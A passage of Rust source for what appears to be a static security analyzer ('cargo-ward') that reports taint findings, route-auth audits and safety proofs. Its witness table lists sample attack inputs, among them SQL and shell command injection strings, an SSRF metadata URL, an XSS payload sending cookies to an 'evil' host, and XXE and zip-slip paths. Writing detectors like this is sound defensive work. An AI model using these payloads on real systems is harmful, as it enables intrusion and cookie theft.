//! Formal security verification runner producing proved unsafe witnesses and proved safe certificates.

use crate::cfg::FunctionCfg;
use crate::config::WardConfig;
use crate::interproc::WorkspaceSummaries;
use crate::ir::{IrStmt, ProgramIr, RuleId, Severity, SourceSpan};
use crate::lattice::{solve_function_lattice, TraceStep};
use crate::registry::RuleRegistry;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap, HashSet};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub rule: RuleId,
    pub code: String,
    pub cwe: String,
    pub severity: Severity,
    pub title: String,
    pub function: String,
    pub span: SourceSpan,
    pub detail: String,
    pub witness: String,
    pub remediation: String,
    pub trace: Vec<TraceStep>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SafetyProof {
    pub rule: RuleId,
    pub code: String,
    pub function: String,
    pub subject: String,
    pub span: SourceSpan,
    pub proof_basis: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RouteAudit {
    pub method: String,
    pub path: String,
    pub handler: String,
    pub status: String, // "PROVED_SAFE" | "PROVED_UNSAFE" | "PUBLIC_INTENTIONAL" | "UNVERIFIED"
    pub basis: String,
    pub span: SourceSpan,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct VerificationReport {
    pub tool: String,
    pub version: String,
    pub files_parsed: usize,
    pub functions_analyzed: usize,
    pub routes_analyzed: usize,
    pub sinks_checked: usize,
    pub elapsed_ms: u128,
    pub findings: Vec<Finding>,
    #[serde(default)]
    pub suppressed_count: usize,
    pub proofs: Vec<SafetyProof>,
    pub route_audits: Vec<RouteAudit>,
    pub parse_errors: Vec<String>,
}

impl VerificationReport {
    pub fn counts_by_severity(&self) -> (usize, usize, usize) {
        let mut crit = 0;
        let mut high = 0;
        let mut med = 0;
        for f in &self.findings {
            match f.severity {
                Severity::Critical => crit += 1,
                Severity::High => high += 1,
                Severity::Medium => med += 1,
            }
        }
        (crit, high, med)
    }
}

pub fn verify_program(program: &ProgramIr, elapsed_ms: u128, include_tests: bool) -> VerificationReport {
    verify_program_with(
        program,
        elapsed_ms,
        include_tests,
        &WardConfig::default(),
        RuleRegistry::builtin(),
    )
}

pub fn verify_program_with(
    program: &ProgramIr,
    elapsed_ms: u128,
    include_tests: bool,
    config: &WardConfig,
    registry: &RuleRegistry,
) -> VerificationReport {
    let summaries = WorkspaceSummaries::compute_with(program, registry);
    let mut findings = Vec::new();
    let mut proofs = Vec::new();
    let mut sinks_checked = 0usize;
    let mut functions_analyzed = 0usize;

    // Map handler short names -> whether EVERY non-error return path is auth-dominated
    let mut handler_auth_proved: HashMap<String, (bool, String, SourceSpan)> = HashMap::new();

    for func in &program.functions {
        if func.is_test && !include_tests {
            continue;
        }
        functions_analyzed += 1;
        let cfg = FunctionCfg::build(func);
        let solution = solve_function_lattice(func, &cfg, &summaries);

        // Track auth dominance across all return blocks / terminal blocks of this function
        let mut auth_on_all_exits = false;
        let mut saw_return = false;
        let mut auth_reason_acc = Vec::new();
        for b in &func.blocks {
            if !cfg.is_reachable(b.id) {
                continue;
            }
            let Some(mut st) = solution.in_states.get(&b.id).cloned() else {
                continue;
            };
            for stmt in &b.stmts {
                match stmt {
                    IrStmt::Sink {
                        rule,
                        sink_name,
                        arg_vars,
                        statically_safe_reason,
                        span,
                    } => {
                        sinks_checked += 1;
                        if let Some(reason) = statically_safe_reason {
                            proofs.push(SafetyProof {
                                rule: *rule,
                                code: rule.code().into(),
                                function: func.qualified_name.clone(),
                                subject: sink_name.clone(),
                                span: span.clone(),
                                proof_basis: reason.clone(),
                            });
                            continue;
                        }
                        let req_mask = rule.required_taint();
                        let mut tainted_hit: Option<(String, Vec<TraceStep>, bool)> = None;
                        let mut applied_guard_reasons: Vec<String> = Vec::new();

                        for av in arg_vars {
                            if let Some(var_state) = st.vars.get(av) {
                                if var_state.taint.intersects(req_mask) {
                                    tainted_hit = Some((
                                        av.clone(),
                                        var_state.trace.clone(),
                                        var_state.dynamic_format,
                                    ));
                                    break;
                                }
                                for g in &var_state.applied_guards {
                                    if !applied_guard_reasons.contains(g) {
                                        applied_guard_reasons.push(g.clone());
                                    }
                                }
                            }
                        }

                        if let Some((tainted_var, mut trace, dyn_fmt)) = tainted_hit {
                            trace.push(TraceStep {
                                kind: "sink".into(),
                                symbol: sink_name.clone(),
                                detail: format!("reaches `{sink_name}` via `{tainted_var}`"),
                                span: span.clone(),
                            });
                            findings.push(Finding {
                                rule: *rule,
                                code: rule.code().into(),
                                cwe: rule.cwe().into(),
                                severity: rule.severity(),
                                title: rule.title().into(),
                                function: func.qualified_name.clone(),
                                span: span.clone(),
                                detail: format!(
                                    "Tainted expression `{tainted_var}` reaches `{sink_name}` with no dominating sanitizer on all CFG paths{}.",
                                    if dyn_fmt { " (constructed via dynamic formatting)" } else { "" }
                                ),
                                witness: concrete_witness(*rule, &tainted_var, sink_name),
                                remediation: remediation_for(*rule).into(),
                                trace,
                            });
                        } else {
                            let basis = if !applied_guard_reasons.is_empty() {
                                format!(
                                    "dominator/lattice proof: tainted input neutralized by {}",
                                    applied_guard_reasons.join(", ")
                                )
                            } else {
                                "lattice fixed point: no external taint reaches sink arguments".into()
                            };
                            proofs.push(SafetyProof {
                                rule: *rule,
                                code: rule.code().into(),
                                function: func.qualified_name.clone(),
                                subject: sink_name.clone(),
                                span: span.clone(),
                                proof_basis: basis,
                            });
                        }
                    }
                    IrStmt::Call {
                        callee,
                        args,
                        checked_error,
                        span,
                    } => {
                        // Interprocedural sink check: does a tainted argument flow into a helper function
                        // whose summary proves that parameter index reaches an unguarded security sink?
                        if let Some(sum) = summaries.lookup(callee) {
                            for ps in &sum.param_sinks {
                                if let Some(passed_var) = args.get(ps.param_index) {
                                    if let Some(var_state) = st.vars.get(passed_var) {
                                        let req = ps.rule.required_taint();
                                        if var_state.taint.intersects(req) {
                                            sinks_checked += 1;
                                            let mut trace = var_state.trace.clone();
                                            trace.push(TraceStep {
                                                kind: "call".into(),
                                                symbol: callee.clone(),
                                                detail: format!(
                                                    "passes tainted `{passed_var}` as param `{}` into `{callee}()`",
                                                    ps.param_name
                                                ),
                                                span: span.clone(),
                                            });
                                            trace.push(TraceStep {
                                                kind: "sink".into(),
                                                symbol: ps.sink_name.clone(),
                                                detail: format!(
                                                    "interprocedural sink `{}` inside `{}`",
                                                    ps.sink_name, ps.callee_fn
                                                ),
                                                span: ps.sink_span.clone(),
                                            });
                                            findings.push(Finding {
                                                rule: ps.rule,
                                                code: ps.rule.code().into(),
                                                cwe: ps.rule.cwe().into(),
                                                severity: ps.rule.severity(),
                                                title: ps.rule.title().into(),
                                                function: func.qualified_name.clone(),
                                                span: span.clone(),
                                                detail: format!(
                                                    "Interprocedural taint flow: `{passed_var}` passes into `{}({})` and reaches unguarded `{}`.",
                                                    callee, ps.param_name, ps.sink_name
                                                ),
                                                witness: concrete_witness(ps.rule, passed_var, &ps.sink_name),
                                                remediation: remediation_for(ps.rule).into(),
                                                trace,
                                            });
                                        }
                                    }
                                }
                            }
                        }
                        let _ = checked_error;
                    }
                    IrStmt::ConfigFinding {
                        rule,
                        detail,
                        witness,
                        span,
                    } => {
                        sinks_checked += 1;
                        findings.push(Finding {
                            rule: *rule,
                            code: rule.code().into(),
                            cwe: rule.cwe().into(),
                            severity: rule.severity(),
                            title: rule.title().into(),
                            function: func.qualified_name.clone(),
                            span: span.clone(),
                            detail: detail.clone(),
                            witness: witness.clone(),
                            remediation: remediation_for(*rule).into(),
                            trace: vec![TraceStep {
                                kind: "config".into(),
                                symbol: rule.code().into(),
                                detail: detail.clone(),
                                span: span.clone(),
                            }],
                        });
                    }
                    IrStmt::LogCheck {
                        vars,
                        macro_name,
                        snippet,
                        span,
                    } => {
                        sinks_checked += 1;
                        if let Some(secret_var) = vars
                            .iter()
                            .find(|v| st.vars.get(*v).map(|s| s.secret).unwrap_or(false))
                        {
                            let mut trace = st
                                .vars
                                .get(secret_var)
                                .map(|s| s.trace.clone())
                                .unwrap_or_default();
                            trace.push(TraceStep {
                                kind: "sink".into(),
                                symbol: format!("{macro_name}!"),
                                detail: format!("logs secret `{secret_var}` via `{snippet}`"),
                                span: span.clone(),
                            });
                            findings.push(Finding {
                                rule: RuleId::CleartextSecretLogging,
                                code: RuleId::CleartextSecretLogging.code().into(),
                                cwe: RuleId::CleartextSecretLogging.cwe().into(),
                                severity: RuleId::CleartextSecretLogging.severity(),
                                title: RuleId::CleartextSecretLogging.title().into(),
                                function: func.qualified_name.clone(),
                                span: span.clone(),
                                detail: format!(
                                    "Secret/credential value `{secret_var}` is interpolated directly into `{macro_name}!` log output."
                                ),
                                witness: format!(
                                    "Cleartext `{secret_var}` written to log stream via `{macro_name}!`."
                                ),
                                remediation: remediation_for(RuleId::CleartextSecretLogging).into(),
                                trace,
                            });
                        }
                    }
                    IrStmt::EqualityCheck {
                        lhs_vars,
                        rhs_vars,
                        snippet,
                        span,
                    } => {
                        sinks_checked += 1;
                        let lhs_secret = lhs_vars
                            .iter()
                            .any(|v| st.vars.get(v).map(|s| s.secret).unwrap_or(false));
                        let rhs_secret = rhs_vars
                            .iter()
                            .any(|v| st.vars.get(v).map(|s| s.secret).unwrap_or(false));
                        if lhs_secret || rhs_secret {
                            let secret_var = lhs_vars
                                .iter()
                                .chain(rhs_vars.iter())
                                .find(|v| st.vars.get(*v).map(|s| s.secret).unwrap_or(false))
                                .cloned()
                                .unwrap_or_else(|| "secret".into());
                            let mut trace = st
                                .vars
                                .get(&secret_var)
                                .map(|s| s.trace.clone())
                                .unwrap_or_default();
                            trace.push(TraceStep {
                                kind: "sink".into(),
                                symbol: "==".into(),
                                detail: format!("short-circuit comparison `{snippet}`"),
                                span: span.clone(),
                            });
                            findings.push(Finding {
                                rule: RuleId::TimingSideChannel,
                                code: RuleId::TimingSideChannel.code().into(),
                                cwe: RuleId::TimingSideChannel.cwe().into(),
                                severity: RuleId::TimingSideChannel.severity(),
                                title: RuleId::TimingSideChannel.title().into(),
                                function: func.qualified_name.clone(),
                                span: span.clone(),
                                detail: format!(
                                    "Secret/MAC value `{secret_var}` compared with non-constant-time `==`/`!=` (`{snippet}`)."
                                ),
                                witness: format!(
                                    "Byte-by-byte short-circuit timing oracle leaks prefix bytes of `{secret_var}`."
                                ),
                                remediation: remediation_for(RuleId::TimingSideChannel).into(),
                                trace,
                            });
                        }
                    }
                    _ => {}
                }
                st.apply_stmt(stmt, &summaries);
            }
            if b.terminates || cfg.graph.neighbors(cfg.block_to_node[&b.id]).next().is_none() {
                if !saw_return {
                    saw_return = true;
                    auth_on_all_exits = st.auth_established;
                } else {
                    auth_on_all_exits = auth_on_all_exits && st.auth_established;
                }
                for r in st.auth_reasons {
                    if !auth_reason_acc.contains(&r) {
                        auth_reason_acc.push(r);
                    }
                }
            }
        }

        // Also check direct dominator-based auth for functions that guard auth in an early-return block
        // (even if early-return error paths exit before auth succeeds, the non-error body is auth-dominated).
        let mut auth_guard_blocks: HashSet<usize> = HashSet::new();
        for b in &func.blocks {
            if solution
                .out_states
                .get(&b.id)
                .map(|s| s.auth_established)
                .unwrap_or(false)
            {
                auth_guard_blocks.insert(b.id);
            }
        }
        let body_has_auth = func.has_auth_extractor
            || auth_on_all_exits
            || !auth_guard_blocks.is_empty();
        let reason_str = if !auth_reason_acc.is_empty() {
            auth_reason_acc.join("; ")
        } else if func.has_auth_extractor {
            "typed auth extractor".into()
        } else {
            "no auth/session guard detected in handler CFG".into()
        };
        handler_auth_proved.insert(func.name.clone(), (body_has_auth, reason_str, func.span.clone()));
    }

    // Hardcoded secrets found outside #[cfg(test)]
    for hs in &program.hardcoded_secrets {
        sinks_checked += 1;
        findings.push(Finding {
            rule: RuleId::HardcodedSecret,
            code: RuleId::HardcodedSecret.code().into(),
            cwe: RuleId::HardcodedSecret.cwe().into(),
            severity: RuleId::HardcodedSecret.severity(),
            title: format!("Hardcoded credential literal ({})", hs.kind),
            function: "<module>".into(),
            span: hs.span.clone(),
            detail: format!("Detected hardcoded {} literal outside test code.", hs.kind),
            witness: format!("Literal prefix: {}", hs.snippet),
            remediation: remediation_for(RuleId::HardcodedSecret).into(),
            trace: vec![TraceStep {
                kind: "source".into(),
                symbol: hs.kind.clone(),
                detail: hs.snippet.clone(),
                span: hs.span.clone(),
            }],
        });
    }

    // Module-level structural findings (`static mut`, `#[derive(Debug)]` on secret structs, DB URI passwords)
    for mf in &program.module_findings {
        sinks_checked += 1;
        findings.push(Finding {
            rule: mf.rule,
            code: mf.rule.code().into(),
            cwe: mf.rule.cwe().into(),
            severity: mf.rule.severity(),
            title: mf.rule.title().into(),
            function: mf.subject.clone(),
            span: mf.span.clone(),
            detail: mf.detail.clone(),
            witness: mf.witness.clone(),
            remediation: remediation_for(mf.rule).into(),
            trace: vec![TraceStep {
                kind: "item".into(),
                symbol: mf.subject.clone(),
                detail: mf.detail.clone(),
                span: mf.span.clone(),
            }],
        });
    }

    // Route Auth Dominator Audit (Axum / Actix / Rocket)
    let mut route_audits = Vec::new();
    for route in &program.routes {
        let is_mutating = matches!(
            route.method.as_str(),
            "POST" | "PUT" | "PATCH" | "DELETE"
        );
        let short_handler = route
            .handler_symbol
            .rsplit("::")
            .next()
            .unwrap_or(&route.handler_symbol);
        let lower_path = route.path.to_ascii_lowercase();
        let is_public_intentional = !is_mutating
            || lower_path.contains("signin")
            || lower_path.contains("login")
            || lower_path.contains("register")
            || lower_path.contains("signup")
            || lower_path.contains("forgot-password")
            || lower_path.contains("reset-password")
            || lower_path.contains("verify-email")
            || lower_path.contains("mfa/verify")
            || lower_path.contains("webhook")
            || lower_path.contains("/public/")
            || lower_path.contains("/health")
            || lower_path.contains("/inquiry")
            || lower_path.contains("/apply")
            || lower_path.contains("/help")
            || lower_path.contains("/auth/magic")
            || lower_path.contains("/signout")
            || lower_path.contains("/v1/decision")
            || lower_path.contains("/v1/hint")
            || lower_path.contains("/api/report")
            || lower_path.contains("/api/command")
            || lower_path == "/mcp";

        if route.middleware_auth {
            let basis = "router middleware layer strictly dominates handler".to_string();
            route_audits.push(RouteAudit {
                method: route.method.clone(),
                path: route.path.clone(),
                handler: route.handler_symbol.clone(),
                status: "PROVED_SAFE".into(),
                basis: basis.clone(),
                span: route.span.clone(),
            });
            proofs.push(SafetyProof {
                rule: RuleId::MissingRouteAuth,
                code: RuleId::MissingRouteAuth.code().into(),
                function: route.handler_symbol.clone(),
                subject: format!("{} {}", route.method, route.path),
                span: route.span.clone(),
                proof_basis: basis,
            });
            continue;
        }

        if let Some((proved, basis, h_span)) = handler_auth_proved.get(short_handler) {
            if *proved {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_SAFE".into(),
                    basis: basis.clone(),
                    span: route.span.clone(),
                });
                proofs.push(SafetyProof {
                    rule: RuleId::MissingRouteAuth,
                    code: RuleId::MissingRouteAuth.code().into(),
                    function: route.handler_symbol.clone(),
                    subject: format!("{} {}", route.method, route.path),
                    span: route.span.clone(),
                    proof_basis: format!("handler CFG auth guard: {basis}"),
                });
            } else if is_public_intentional {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PUBLIC_INTENTIONAL".into(),
                    basis: "read-only or intentionally unauthenticated endpoint (auth/webhook/public)".into(),
                    span: route.span.clone(),
                });
            } else {
                route_audits.push(RouteAudit {
                    method: route.method.clone(),
                    path: route.path.clone(),
                    handler: route.handler_symbol.clone(),
                    status: "PROVED_UNSAFE".into(),
                    basis: basis.clone(),
                    span: route.span.clone(),
                });
                findings.push(Finding {
                    rule: RuleId::MissingRouteAuth,
                    code: RuleId::MissingRouteAuth.code().into(),
                    cwe: RuleId::MissingRouteAuth.cwe().into(),
                    severity: RuleId::MissingRouteAuth.severity(),
                    title: RuleId::MissingRouteAuth.title().into(),
                    function: route.handler_symbol.clone(),
                    span: h_span.clone(),
                    detail: format!(
                        "Mutating route `{} {}` dispatches to `{}` without a dominating auth extractor, router middleware layer or session check.",
                        route.method, route.path, route.handler_symbol
                    ),
                    witness: format!(
                        "Unauthenticated HTTP `{} {}` reaches `{}` directly.",
                        route.method, route.path, short_handler
                    ),
                    remediation: remediation_for(RuleId::MissingRouteAuth).into(),
                    trace: vec![
                        TraceStep {
                            kind: "route".into(),
                            symbol: format!("{} {}", route.method, route.path),
                            detail: "registered without auth middleware layer".into(),
                            span: route.span.clone(),
                        },
                        TraceStep {
                            kind: "handler".into(),
                            symbol: route.handler_symbol.clone(),
                            detail: "no dominating session/auth extractor or guard in CFG".into(),
                            span: h_span.clone(),
                        },
                    ],
                });
            }
        } else {
            route_audits.push(RouteAudit {
                method: route.method.clone(),
                path: route.path.clone(),
                handler: route.handler_symbol.clone(),
                status: if is_public_intentional {
                    "PUBLIC_INTENTIONAL".into()
                } else {
                    "UNVERIFIED".into()
                },
                basis: "handler symbol outside parsed crate scope or closure".into(),
                span: route.span.clone(),
            });
        }
    }

    // Deduplicate identical findings at the exact same (rule, file, line)
    let mut seen_key: BTreeMap<(String, String, usize), bool> = BTreeMap::new();
    findings.retain(|f| {
        let key = (f.code.clone(), f.span.file.display().to_string(), f.span.line);
        seen_key.insert(key, true).is_none()
    });

    // Apply `ward.toml` global ignore_rules and inline `// ward:allow WARD-XXX-NNN` suppressions
    let config_ignored: HashSet<String> = config
        .ignore_rules
        .iter()
        .map(|r| r.to_ascii_uppercase())
        .collect();
    let before_suppression = findings.len();
    findings.retain(|f| {
        let code_up = f.code.to_ascii_uppercase();
        let cwe_up = f.cwe.to_ascii_uppercase();
        if config_ignored.contains(&code_up) || config_ignored.contains(&cwe_up) {
            return false;
        }
        if let Some(file_sup) = program.inline_suppressions.get(&f.span.file) {
            if let Some(line_sup) = file_sup.get(&f.span.line) {
                if line_sup.contains("ALL")
                    || line_sup.contains(&code_up)
                    || line_sup.contains(&cwe_up)
                {
                    return false;
                }
            }
        }
        true
    });
    let suppressed_count = before_suppression.saturating_sub(findings.len());

    // Sort findings by severity desc, then file/line
    findings.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.span.file.cmp(&b.span.file))
            .then_with(|| a.span.line.cmp(&b.span.line))
    });

    VerificationReport {
        tool: "cargo-ward".into(),
        version: env!("CARGO_PKG_VERSION").into(),
        files_parsed: program.files_parsed,
        functions_analyzed,
        routes_analyzed: route_audits.len(),
        sinks_checked,
        elapsed_ms,
        findings,
        suppressed_count,
        proofs,
        route_audits,
        parse_errors: program.parse_errors.clone(),
    }
}

pub fn concrete_witness(rule: RuleId, var: &str, sink: &str) -> String {
    match rule {
        RuleId::SqlInjection => {
            format!("{var} = \"' OR 1=1 --\" reaches dynamic SQL sink `{sink}` without parameterized `.bind()`")
        }
        RuleId::PathTraversal => {
            format!("{var} = \"/etc/passwd\" (or \"../../etc/passwd\") overwrites base path in `{sink}` without canonicalize()+starts_with() guard")
        }
        RuleId::CommandInjection => {
            format!("{var} = \"; id #\" reaches OS command sink `{sink}` without allowlist validation")
        }
        RuleId::Ssrf => {
            format!("{var} = \"http://169.254.169.254/latest/meta-data/\" reaches outbound request `{sink}` without public-IP egress validation")
        }
        RuleId::OpenRedirect => {
            format!("{var} = \"https://evil.example\" (or \"//evil.example\") reaches `{sink}` without relative-path guard")
        }
        RuleId::TimingSideChannel => {
            format!("Non-constant-time `==`/`!=` on `{var}` leaks secret bytes via response timing")
        }
        RuleId::RemotePanicDos => {
            format!("{var} = \"\\u{{1F600}}\" (multi-byte UTF-8) or empty/malformed payload triggers runtime panic at `{sink}`")
        }
        RuleId::UnsafeTaintedReach => {
            format!("Attacker-controlled `{var}` reaches `unsafe` sink `{sink}` without a dominating bounds check")
        }
        RuleId::MissingRouteAuth => format!("Unauthenticated request reaches `{sink}`"),
        RuleId::HardcodedSecret => {
            format!("Static credential literal `{var}` committed to source code")
        }
        RuleId::PermissiveCors => {
            "Cross-origin attacker page can issue credentialed browser requests and read responses".into()
        }
        RuleId::UnboundedDeserialization => {
            format!("16-byte crafted payload with huge length prefix in `{var}` triggers OOM panic in `{sink}`")
        }
        RuleId::DisabledTlsVerification => {
            "Active network MitM with self-signed certificate intercepts outbound TLS traffic silently".into()
        }
        RuleId::JwtSignatureBypass => {
            "Attacker-forged JWT claims (`{\"role\":\"admin\"}`) accepted without verifying cryptographic signature".into()
        }
        RuleId::HtmlXss => {
            format!("{var} = \"<script>fetch('//evil/?c='+document.cookie)</script>\" renders unescaped HTML in `{sink}`")
        }
        RuleId::WeakCryptoHash => {
            format!("Collision / preimage / rainbow-table attack breaks weak primitive `{sink}`")
        }
        RuleId::InsecurePrng => {
            format!("Predictable PRNG state in `{sink}` allows offline prediction of future tokens/secrets")
        }
        RuleId::ZipSlipTraversal => {
            format!("Archive member `../../etc/cron.d/pwn` escapes extraction root in `{sink}`")
        }
        RuleId::InsecureCookieFlags => {
            "Session cookie readable by JavaScript (`http_only(false)`) or transmitted over plaintext HTTP (`secure(false)`)".into()
        }
        RuleId::DynamicRegexDos => {
            format!("Attacker-supplied regex `{var}` triggers exponential backtracking or excessive DFA compilation memory in `{sink}`")
        }
        RuleId::CleartextSecretLogging => {
            format!("Cleartext secret `{var}` persisted to centralized logs / stdout via `{sink}`")
        }
        RuleId::HttpHeaderInjection => {
            format!("{var} = \"a\\\"; Domain=.evil.com\" or CRLF injects arbitrary HTTP header directives into `{sink}`")
        }
        RuleId::NoSqlInjection => {
            format!("{var} = \"{{\\\"$ne\\\": null}}\" or attacker command manipulates `{sink}`")
        }
        RuleId::TemplateInjection => {
            format!("{var} = \"{{{{ self }}}}\" executes arbitrary template expressions in `{sink}`")
        }
        RuleId::CodeScriptInjection => {
            format!("Attacker-controlled `{var}` executes arbitrary code/script inside `{sink}`")
        }
        RuleId::LdapInjection => {
            format!("{var} = \"*)(uid=*))(|(uid=*\" alters LDAP filter logic in `{sink}`")
        }
        RuleId::EmailHeaderInjection => {
            format!("{var} = \"Hi\\r\\nBcc: victim@corp\" injects arbitrary SMTP headers in `{sink}`")
        }
        RuleId::JwtExpirationDisabled => {
            "Expired or indefinitely replayed JWT remains accepted forever (`validate_exp = false`)".into()
        }
        RuleId::DebugAuthBypass => {
            "Setting bypass environment variable or debug build disables authentication globally".into()
        }
        RuleId::BrokenCipherMode => {
            format!("Cipher `{sink}` leaks plaintext structure (ECB) or succumbs to key/padding oracle attacks")
        }
        RuleId::StaticIvOrNonce => {
            "Static IV/nonce reuse across messages reveals plaintext XOR and breaks AEAD authentication key".into()
        }
        RuleId::WeakAsymmetricKeySize => {
            "Short RSA modulus (< 2048 bits) can be factored offline to recover private keys".into()
        }
        RuleId::WeakPasswordKdf => {
            "GPU cracking recovers passwords orders of magnitude faster without Argon2id/high-cost KDF".into()
        }
        RuleId::HardcodedCryptoKey => {
            "Anyone with binary or repo access can forge tokens or decrypt all application data".into()
        }
        RuleId::CleartextSecretTransmission => {
            "Credentials sent over unencrypted `http://` can be sniffed on any intermediate network hop".into()
        }
        RuleId::WeakTlsProtocolVersion => {
            "Active network attacker downgrades TLS handshake to broken TLS 1.0/1.1 ciphers".into()
        }
        RuleId::UninitializedMemoryUb => {
            "Reading uninitialized bytes triggers instant Rust undefined behavior and leaks heap secrets".into()
        }
        RuleId::CStringUseAfterFree => {
            "Temporary `CString` drops at semicolon while raw `*const c_char` pointer dangles into freed memory".into()
        }
        RuleId::FfiUncaughtPanicUb => {
            "Unwinding across `extern \"C\"` triggers undefined behavior / process abort".into()
        }
        RuleId::MutableStaticGlobalUb => {
            "Concurrent access to `static mut` creates aliased mutable references (UB) and data races".into()
        }
        RuleId::UncheckedZeroCopyDeser => {
            format!("Crafted bytes in `{var}` corrupt pointers/enums via unchecked zero-copy cast in `{sink}`")
        }
        RuleId::DecompressionBomb => {
            "Kilobyte gzip/zstd/brotli bomb expands to gigabytes via unbounded `read_to_end`, crashing the process".into()
        }
        RuleId::InsecureTempFile => {
            "Predictable `/tmp/` filename enables symlink attack or cross-user file clobbering".into()
        }
        RuleId::WorldWritablePermissions => {
            "Any local user or compromised sidecar can read/overwrite `0o777`/`0o666` file".into()
        }
        RuleId::DisabledBodyLimit => {
            "Single unauthenticated multi-gigabyte POST body exhausts server RAM immediately".into()
        }
        RuleId::UnboundedAllocation => {
            format!("{var} = 10_000_000_000 triggers immediate OOM abort inside `{sink}`")
        }
        RuleId::HandlerMemoryLeak => {
            "Repeated HTTP requests permanently leak heap memory until OOM kill".into()
        }
        RuleId::BlockingCallInAsync => {
            "Concurrent requests block all Tokio worker threads, stalling every other connection".into()
        }
        RuleId::StdMutexAcrossAwait => {
            "Holding `std::sync::MutexGuard` across `.await` deadlocks the async executor".into()
        }
        RuleId::DebugDeriveOnSecretStruct => {
            "Formatting struct with `{:?}` prints cleartext secret fields into logs and error traces".into()
        }
        RuleId::HardcodedDbUriPassword => {
            "Embedded database/broker password in source URI grants direct datastore access".into()
        }
        RuleId::ErrorDebugLeakInResponse => {
            "Internal SQL queries, table names or file paths exposed to remote callers via `{:?}`".into()
        }
        RuleId::McpToolCommandInjection => {
            format!("Prompt-injected MCP tool argument `{var}` reaches dangerous sink `{sink}`")
        }
        RuleId::SystemPromptInjection => {
            format!("Attacker-controlled `{var}` overrides LLM instructions inside `{sink}`")
        }
        RuleId::BuildScriptSupplyChain => {
            "Build script executes remote download or outbound network call at `cargo build` time".into()
        }
        RuleId::ExpressionInjection => {
            format!("Attacker expression `{var}` reaches dynamic evaluator `{sink}`")
        }
        RuleId::CsvFormulaInjection => {
            format!("{var} = \"=HYPERLINK(\\\"https://evil\\\")\" executes spreadsheet formula via `{sink}`")
        }
        RuleId::XmlXxe => {
            format!("External entity `<!ENTITY xxe SYSTEM \"file:///etc/passwd\">` parsed in `{sink}`")
        }
        RuleId::UnrestrictedFileUpload => {
            format!("Client multipart filename `{var}` controls upload destination path or extension")
        }
        RuleId::CommandArgumentInjection => {
            format!("{var} = \"--upload-pack=sh -c id\" injects arbitrary CLI option into `{sink}`")
        }
        RuleId::HostHeaderInjection => {
            "Forged `Host: evil.example` header poisons generated password-reset or OAuth callback link".into()
        }
        RuleId::WebSocketOriginMissing => {
            "Cross-site attacker page opens authenticated WebSocket session via browser cookies (CSWSH)".into()
        }
        RuleId::HttpClientNoTimeout => {
            "Slowloris upstream holds socket open forever, exhausting worker pool without client timeout".into()
        }
        RuleId::FilesystemToctou => {
            "Local attacker swaps target file with symlink between `exists()` check and `write`/`open`".into()
        }
        RuleId::UnsafeNullPtrDeref => {
            format!("Null pointer `{var}` dereferenced in `unsafe` without dominating `.is_null()` check")
        }
        RuleId::UnsafeSendSyncImpl => {
            "Manual `unsafe impl Send`/`Sync` can introduce data races if inner pointers lack synchronization".into()
        }
        RuleId::UntrustedDivideByZero => {
            format!("{var} = 0 triggers runtime integer divide-by-zero panic in handler")
        }
        RuleId::HandlerLockPoisoning => {
            "Single panic while holding `std::sync::Mutex` poisons lock and panics every future request".into()
        }
        RuleId::SecretInQueryParam => {
            format!("Sensitive query parameter `{var}` is recorded in reverse-proxy, CDN and browser history logs")
        }
        RuleId::UnpinnedCargoDependency => {
            "Unpinned git branch or `*` dependency silently pulls tampered upstream commits on build".into()
        }
    }
}

pub fn remediation_for(rule: RuleId) -> &'static str {
    match rule {
        RuleId::SqlInjection => {
            "Use compile-time checked or parameterized queries (`sqlx::query(\"SELECT ... WHERE id = $1\").bind(val)`), never `format!()` into SQL."
        }
        RuleId::PathTraversal => {
            "Reject absolute paths and `..` components, or canonicalize both base and joined path and verify `canon.starts_with(&base_canon)` before I/O."
        }
        RuleId::CommandInjection => {
            "Avoid invoking shells (`sh -c`); pass a fixed binary name to `Command::new` and validate untrusted arguments against a strict allowlist."
        }
        RuleId::Ssrf => {
            "Parse the URL, require HTTPS, resolve DNS and verify all resolved IPs are globally routable (blocking loopback, RFC1918, link-local and cloud metadata) before connecting."
        }
        RuleId::OpenRedirect => {
            "Validate redirect targets to start with a single `/` (`path.starts_with('/') && !path.starts_with(\"//\") && !path.contains('\\\\')`)."
        }
        RuleId::TimingSideChannel => {
            "Use `subtle::ConstantTimeEq` (`bool::from(a.as_bytes().ct_eq(b.as_bytes()))`) or `hmac::Mac::verify_slice` for secret/MAC comparisons."
        }
        RuleId::RemotePanicDos => {
            "Avoid `.unwrap()`/`.expect()` and raw byte slicing `&s[..n]` on untrusted input; use `.get(..)`, `is_char_boundary`, or return `400 Bad Request`."
        }
        RuleId::UnsafeTaintedReach => {
            "Validate slice lengths and indices with dominating bounds checks before entering `unsafe`, or replace with safe slice indexing (`.get()`)."
        }
        RuleId::MissingRouteAuth => {
            "Attach an authentication middleware layer or require a verified session/auth extractor before executing state mutations."
        }
        RuleId::HardcodedSecret => {
            "Load secrets from environment variables or a KMS/secret manager; never commit static credentials or private keys."
        }
        RuleId::PermissiveCors => {
            "Restrict `allow_origin` to explicit trusted origins rather than `CorsLayer::permissive()` or `Any` when credentials are enabled."
        }
        RuleId::UnboundedDeserialization => {
            "Use bounded deserialization options (`.with_limit(MAX_BYTES)`) and enforce strict request body limits."
        }
        RuleId::DisabledTlsVerification => {
            "Remove `danger_accept_invalid_certs(true)` / `danger_accept_invalid_hostnames(true)` and verify server certificates against trusted roots."
        }
        RuleId::JwtSignatureBypass => {
            "Use `jsonwebtoken::decode` with an explicit allowlisted algorithm (`Validation::new(Algorithm::EdDSA)` or `RS256`/`HS256`) and verify signatures on every request."
        }
        RuleId::HtmlXss => {
            "Escape untrusted values with `html_escape::encode_text` / `ammonia::clean` or render through an auto-escaping template engine (Askama / Tera)."
        }
        RuleId::WeakCryptoHash => {
